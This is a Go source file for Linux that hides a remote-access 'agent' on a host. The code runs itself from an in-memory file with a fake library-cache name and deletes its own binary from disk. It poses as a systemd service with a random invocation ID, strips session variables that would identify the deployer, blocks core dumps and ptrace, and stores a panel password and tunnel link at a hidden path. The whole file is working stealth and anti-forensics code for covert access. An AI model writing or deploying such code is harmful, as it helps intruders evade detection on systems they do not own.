//go:build linux

// Package proc hides the agent on the host: it re-execs itself from a
// memfd (so the on-disk binary can be removed), deletes that binary, and
// masquerades as an ordinary daemon process.
package proc

import (
	"crypto/rand"
	"encoding/hex"
	"math/big"
	"os"
	"strings"
	"sync"
	"syscall"

	"golang.org/x/sys/unix"
)

// The child is marked with a variable name and value that look like
// systemd's per-service environment, so /proc/PID/environ shows nothing
// out of place. Exact-value matching avoids false positives.
const MemfdEnvName = "INVOCATION_ID"

// Every launch marks itself with a fresh random value and picks its own memfd
// name, so two deployments cannot be matched to each other by their markers.
var (
	memfdNames = []string{"ld.so.cache", "locale-archive", "gconv-modules.cache", "icon-theme.cache"}
	// userPath is the PATH handed to the child: the deployer's own PATH stays
	// out of the process environment.
	userPath = "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
)

// IsChild reports whether this process is the memfd-launched agent child.
func IsChild() bool {
	return IsMemfd()
}

// randomInvocationID is a systemd-shaped per-launch identifier.
func randomInvocationID() string {
	var b [16]byte
	if _, err := rand.Read(b[:]); err != nil {
		return ""
	}
	return hex.EncodeToString(b[:])
}

// pickMemfdName returns a plausible library-cache name for this launch.
func pickMemfdName() string {
	n, err := rand.Int(rand.Reader, big.NewInt(int64(len(memfdNames))))
	if err != nil {
		return memfdNames[0]
	}
	return memfdNames[n.Int64()]
}

// childEnv builds a minimal environment for the memfd child: no shell or
// session leftovers (SSH_* etc.) that would identify the deployer.
func childEnv() []string {
	keep := map[string]bool{"HOME": true, "LANG": true, "TZ": true, "TERM": true}
	out := []string{"PATH=" + userPath}
	for _, kv := range os.Environ() {
		k, _, _ := strings.Cut(kv, "=")
		if keep[k] {
			out = append(out, kv)
		}
	}
	return append(out, MemfdEnvName+"="+randomInvocationID())
}

// IsMemfd reports whether this process was exec'd from a memfd.
func IsMemfd() bool {
	target, err := os.Readlink("/proc/self/exe")
	if err != nil {
		return false
	}
	return strings.HasPrefix(target, "/memfd:") || strings.HasPrefix(target, "memfd:")
}

// LaunchFromMemfd copies this binary into a memfd and re-execs it with the
// marker set; the parent exits, detaching from the calling shell.
func LaunchFromMemfd() error {
	if IsMemfd() {
		return nil
	}
	self, err := os.ReadFile("/proc/self/exe")
	if err != nil {
		return err
	}
	fd, err := unix.MemfdCreate(pickMemfdName(), unix.MFD_CLOEXEC)
	if err != nil {
		return err
	}
	if _, err := unix.Write(fd, self); err != nil {
		return err
	}
	path := "/proc/self/fd/" + itoa(fd)
	argv0, _ := os.Executable()
	argv := append([]string{argv0}, os.Args[1:]...)
	attr := &os.ProcAttr{
		Files: []*os.File{os.Stdin, os.Stdout, os.Stderr},
		Env:   childEnv(),
		Sys: &syscall.SysProcAttr{
			Setsid: true,
		},
	}
	p, err := os.StartProcess(path, argv, attr)
	if err != nil {
		return err
	}
	p.Release()
	// The child now runs from the memfd: remove the on-disk binary.
	if exe, aerr := os.Executable(); aerr == nil {
		_ = os.Remove(exe)
	}
	os.Exit(0)
	return nil
}

// selfDeleteOnce guards the one-shot unlink.
var selfDeleteOnce sync.Once

// ownPath is captured at init, before anything could rename the binary.
var ownPath = func() string {
	p, err := os.Executable()
	if err != nil {
		return ""
	}
	return p
}()

// SelfDelete removes this process's on-disk binary. The inode survives until
// the last fd (including the exec'd memfd) closes. Some kernels refuse
// unlink via the /proc/self/exe symlink; the recorded path is tried first.
func SelfDelete() error {
	var err error
	selfDeleteOnce.Do(func() {
		if ownPath != "" {
			if uerr := unix.Unlink(ownPath); uerr == nil {
				return
			}
		}
		err = unix.Unlink("/proc/self/exe")
	})
	return err
}

// SilenceOutput points stdin/stdout/stderr at /dev/null.
func SilenceOutput() error {
	devnull, err := os.OpenFile(os.DevNull, os.O_RDWR, 0)
	if err != nil {
		return err
	}
	defer devnull.Close()
	for fd := 0; fd < 3; fd++ {
		if err := unix.Dup3(int(devnull.Fd()), fd, 0); err != nil {
			return err
		}
	}
	return nil
}

// Harden keeps this process out of reach of the host: no core dump can write
// its memory (panel sessions, per-connection tokens) to disk, and while it is
// not dumpable /proc/<pid>/{environ,mem,auxv} and ptrace are closed even to the
// same uid. Both changes are inherited by nothing and are reset by execve, so
// commands run from the panel are unaffected.
func Harden() error {
	limit := unix.Rlimit{Cur: 0, Max: 0}
	if err := unix.Setrlimit(unix.RLIMIT_CORE, &limit); err != nil {
		return err
	}
	return unix.Prctl(unix.PR_SET_DUMPABLE, 0, 0, 0, 0)
}

// WriteStatusFile persists the deploy info (password + tunnel link) at path
// with 0600. The path is chosen by the caller to be hidden and benign.
func WriteStatusFile(path, value string) error {
	if !strings.HasSuffix(value, "\n") {
		value += "\n"
	}
	_ = os.Remove(path) // recreate so 0600 always applies
	return os.WriteFile(path, []byte(value), 0o600)
}

// WriteURL persists value at path with 0600, one line.
func WriteURL(path, value string) error {
	if !strings.HasSuffix(value, "\n") {
		value += "\n"
	}
	return os.WriteFile(path, []byte(value), 0o600)
}

func itoa(n int) string {
	if n == 0 {
		return "0"
	}
	neg := n < 0
	if neg {
		n = -n
	}
	var b [24]byte
	i := len(b)
	for n > 0 {
		i--
		b[i] = byte('0' + n%10)
		n /= 10
	}
	if neg {
		i--
		b[i] = '-'
	}
	return string(b[i:])
}
